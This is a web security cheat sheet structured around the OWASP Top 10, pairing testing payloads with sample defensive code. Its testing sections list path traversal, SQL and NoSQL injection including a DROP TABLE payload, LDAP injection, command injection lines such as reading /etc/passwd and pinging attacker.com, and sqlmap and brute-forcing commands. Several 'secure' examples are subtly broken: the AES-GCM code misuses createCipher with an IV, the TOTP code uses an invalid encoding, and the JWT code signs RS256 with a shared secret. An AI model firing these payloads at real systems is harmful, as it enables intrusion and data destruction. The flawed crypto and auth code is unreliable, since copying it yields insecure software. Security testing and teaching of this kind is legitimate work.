# OWASP Security Cheat Sheet

Comprehensive guide to OWASP Top 10 vulnerabilities, testing methods, and security best practices.

---

## Table of Contents
- [OWASP Top 10 2021](#owasp-top-10-2021)
- [Testing Methodologies](#testing-methodologies)
- [Security Headers](#security-headers)
- [Authentication Security](#authentication-security)
- [Input Validation](#input-validation)
- [Session Management](#session-management)
- [Cryptography](#cryptography)
- [Secure Coding Practices](#secure-coding-practices)

---

## OWASP Top 10 2021

| Rank | Vulnerability | Description | Impact |
|------|---------------|-------------|---------|
| A01 | Broken Access Control | Missing or ineffective access controls | Unauthorized access to data/functions |
| A02 | Cryptographic Failures | Weak crypto or plaintext data | Data exposure, identity theft |
| A03 | Injection | Untrusted data sent as commands | Data loss, corruption, unauthorized access |
| A04 | Insecure Design | Missing security controls in design | Wide range of attacks possible |
| A05 | Security Misconfiguration | Improper security settings | System compromise |
| A06 | Vulnerable Components | Using components with known vulnerabilities | Various attacks depending on component |
| A07 | Authentication Failures | Broken authentication implementation | Account takeover, identity theft |
| A08 | Software Integrity Failures | Code without integrity verification | Unauthorized code execution |
| A09 | Logging Failures | Insufficient logging and monitoring | Delayed breach detection |
| A10 | Server-Side Request Forgery | SSRF attacks | Internal system access |

## Testing Methodologies

### A01: Broken Access Control Testing
```bash
# Testing techniques
# 1. Direct object references
GET /user/profile?id=123  # Try changing ID to access other users
GET /admin/users          # Test admin endpoints without auth

# 2. Path traversal
GET /files?name=../../../etc/passwd
GET /download?file=../../../../etc/shadow

# 3. Privilege escalation
POST /user/update {"role": "admin"}  # Try to elevate privileges
```

### A02: Cryptographic Failures Testing
```bash
# Check for weak encryption
openssl s_client -connect target.com:443 -cipher 'ALL:!ECDH:!aNULL:!NULL'

# Test for weak hashing
# Look for MD5, SHA1 usage in responses/source code

# Check for hardcoded secrets
grep -r "password\|secret\|key" source-code/
git log --all --full-history -- "*.env" "*.config"
```

### A03: Injection Testing
```sql
-- SQL Injection payloads
' OR '1'='1
'; DROP TABLE users; --
' UNION SELECT username, password FROM users --

-- NoSQL Injection (MongoDB)
{"$ne": null}
{"$regex": ".*"}
{"$where": "function() { return true; }"}
```

```bash
# Command Injection
; cat /etc/passwd
| whoami
& ping -c 4 attacker.com

# LDAP Injection
*)(uid=*))(|(uid=*
*)(|(password=*))
```

### A04: Insecure Design Testing
```bash
# Business logic flaws
# 1. Race conditions
curl -X POST api/transfer & curl -X POST api/transfer

# 2. Workflow bypassing
# Skip payment verification steps
# Access restricted functionality without prerequisites

# 3. Price manipulation
POST /purchase {"item_id": 1, "price": 0.01}
```

## Security Headers

### Essential Security Headers
```http
# Content Security Policy
Content-Security-Policy: default-src 'self'; script-src 'self' 'unsafe-inline'

# HTTP Strict Transport Security
Strict-Transport-Security: max-age=31536000; includeSubDomains

# X-Frame-Options
X-Frame-Options: DENY

# X-Content-Type-Options
X-Content-Type-Options: nosniff

# Referrer Policy
Referrer-Policy: strict-origin-when-cross-origin

# Permissions Policy
Permissions-Policy: geolocation=(), microphone=(), camera=()
```

### Security Headers Testing
```bash
# Check headers with curl
curl -I https://target.com

# Using security scanner
nikto -h https://target.com

# Check CSP
curl -H "Content-Security-Policy: default-src 'none'" https://target.com
```

## Authentication Security

### Multi-Factor Authentication Implementation
```javascript
// TOTP Implementation
const generateTOTPSecret = () => {
  return crypto.randomBytes(20).toString('base32');
};

const verifyTOTP = (token, secret) => {
  const authenticator = require('authenticator');
  return authenticator.verifyToken(secret, token);
};
```

### JWT Security
```javascript
// Secure JWT implementation
const jwt = require('jsonwebtoken');

// Generate token with proper settings
const token = jwt.sign(
  { userId: user.id, role: user.role },
  process.env.JWT_SECRET,
  { 
    expiresIn: '15m',
    issuer: 'your-app',
    audience: 'your-users',
    algorithm: 'RS256'  // Use asymmetric algorithm
  }
);

// Verify token
const verifyToken = (token) => {
  try {
    return jwt.verify(token, publicKey, {
      issuer: 'your-app',
      audience: 'your-users',
      algorithms: ['RS256']
    });
  } catch (error) {
    throw new Error('Invalid token');
  }
};
```

### Session Security
```javascript
// Secure session configuration
app.use(session({
  secret: process.env.SESSION_SECRET,
  resave: false,
  saveUninitialized: false,
  cookie: {
    secure: true,      // HTTPS only
    httpOnly: true,    // Prevent XSS
    maxAge: 900000,    // 15 minutes
    sameSite: 'strict' // CSRF protection
  },
  name: 'sessionId'    // Don't reveal technology
}));
```

## Input Validation

### Validation Patterns
```javascript
// Email validation (RFC compliant)
const emailRegex = /^[a-zA-Z0-9.!#$%&'*+/=?^_`{|}~-]+@[a-zA-Z0-9](?:[a-zA-Z0-9-]{0,61}[a-zA-Z0-9])?(?:\.[a-zA-Z0-9](?:[a-zA-Z0-9-]{0,61}[a-zA-Z0-9])?)*$/;

// SQL Injection prevention
const query = 'SELECT * FROM users WHERE id = ?';
db.query(query, [userId]); // Use parameterized queries

// XSS Prevention
const sanitizeHtml = require('sanitize-html');
const clean = sanitizeHtml(userInput, {
  allowedTags: ['b', 'i', 'em', 'strong'],
  allowedAttributes: {}
});
```

### Input Sanitization
```python
# Python input validation
import re
import html

def validate_username(username):
    # Only alphanumeric and underscore, 3-20 chars
    pattern = r'^[a-zA-Z0-9_]{3,20}$'
    return bool(re.match(pattern, username))

def sanitize_html(text):
    return html.escape(text)

def validate_file_upload(filename):
    allowed_extensions = {'.txt', '.pdf', '.jpg', '.png'}
    extension = os.path.splitext(filename)[1].lower()
    return extension in allowed_extensions
```

## Cryptography

### Secure Password Handling
```python
# Python secure password hashing
import bcrypt
import secrets

# Generate salt and hash password
def hash_password(password):
    salt = bcrypt.gensalt(rounds=12)
    return bcrypt.hashpw(password.encode('utf-8'), salt)

# Verify password
def verify_password(password, hashed):
    return bcrypt.checkpw(password.encode('utf-8'), hashed)

# Generate secure token
def generate_token(length=32):
    return secrets.token_urlsafe(length)
```

### Encryption Best Practices
```javascript
// AES-GCM encryption (Node.js)
const crypto = require('crypto');

function encrypt(text, key) {
  const iv = crypto.randomBytes(16);
  const cipher = crypto.createCipher('aes-256-gcm', key, iv);
  
  let encrypted = cipher.update(text, 'utf8', 'hex');
  encrypted += cipher.final('hex');
  
  const authTag = cipher.getAuthTag();
  
  return {
    iv: iv.toString('hex'),
    encrypted: encrypted,
    authTag: authTag.toString('hex')
  };
}

function decrypt(encryptedData, key) {
  const decipher = crypto.createDecipher('aes-256-gcm', key, 
    Buffer.from(encryptedData.iv, 'hex'));
  
  decipher.setAuthTag(Buffer.from(encryptedData.authTag, 'hex'));
  
  let decrypted = decipher.update(encryptedData.encrypted, 'hex', 'utf8');
  decrypted += decipher.final('utf8');
  
  return decrypted;
}
```

## Secure Coding Practices

### SQL Injection Prevention
```php
// PHP - Use prepared statements
$stmt = $pdo->prepare('SELECT * FROM users WHERE email = ? AND status = ?');
$stmt->execute([$email, $status]);
$users = $stmt->fetchAll();

// DON'T: Direct string concatenation
// $query = "SELECT * FROM users WHERE email = '$email'";  // VULNERABLE
```

### XSS Prevention
```javascript
// Content Security Policy
app.use((req, res, next) => {
  res.setHeader('Content-Security-Policy', 
    "default-src 'self'; script-src 'self'; style-src 'self' 'unsafe-inline'");
  next();
});

// Output encoding
function escapeHtml(text) {
  const map = {
    '&': '&amp;',
    '<': '&lt;',
    '>': '&gt;',
    '"': '&quot;',
    "'": '&#039;'
  };
  return text.replace(/[&<>"']/g, m => map[m]);
}
```

### CSRF Protection
```javascript
// Express.js CSRF protection
const csrf = require('csurf');
app.use(csrf({ cookie: true }));

app.get('/form', (req, res) => {
  res.render('form', { csrfToken: req.csrfToken() });
});
```

## Security Testing Tools

### Automated Scanning
```bash
# OWASP ZAP
zap-baseline.py -t https://target.com
zap-full-scan.py -t https://target.com

# Nikto web scanner
nikto -h https://target.com -C all

# SQLMap
sqlmap -u "https://target.com/page?id=1" --dbs
sqlmap -u "https://target.com/page" --data="id=1&name=test" --dbs
```

### Manual Testing
```bash
# Directory brute forcing
dirb https://target.com /usr/share/wordlists/dirb/common.txt
gobuster dir -u https://target.com -w /usr/share/wordlists/common.txt

# Subdomain enumeration
sublist3r -d target.com
amass enum -d target.com

# SSL/TLS testing
testssl.sh https://target.com
sslscan target.com:443
```

---

## Resources
- [OWASP Top 10](https://owasp.org/www-project-top-ten/)
- [OWASP Testing Guide](https://owasp.org/www-project-web-security-testing-guide/)
- [OWASP Cheat Sheets](https://cheatsheetseries.owasp.org/)
- [NIST Cybersecurity Framework](https://www.nist.gov/cyberframework)

---
*Originally compiled from various sources. Contributions welcome!*